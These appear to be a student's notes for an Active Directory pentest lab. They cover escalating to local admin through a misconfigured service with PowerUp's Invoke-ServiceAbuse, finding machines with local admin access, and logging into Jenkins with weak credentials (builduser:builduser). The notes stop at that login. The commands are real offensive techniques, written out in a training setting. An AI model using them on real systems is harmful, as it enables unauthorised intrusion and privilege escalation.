**Exploit a service on dcorp-studentx and elevate privileges to local administrator.** 
```
. .\PowerUp.ps1
Invoke-AllChecks
```
>AbyssWebServer 

```powershell
Invoke-ServiceAbuse -Name 'AbyssWebServer'
```
![[Pasted image 20260823172252.png]]
> john:Password123! as a Local Admin

This is [[Flag 5]]

**Identify a machine in the domain where studentx has local administrative access.**
```powershell
Find-LocalAdminAccess -Verbose
```
>`dcorp-ci`
>`dcorp-adminsrv`
>`dcorp-appsrv`
>`dcorp-mgmt`

**Using privileges of a user on Jenkins on 172.16.3.11:8080, get admin privileges on 172.16.3.11 - the dcorp-ci server**
```HTTP
172.16.3.11:8080
```
![[Pasted image 20260823173421.png]]

Try to login builduser:builduser and It's work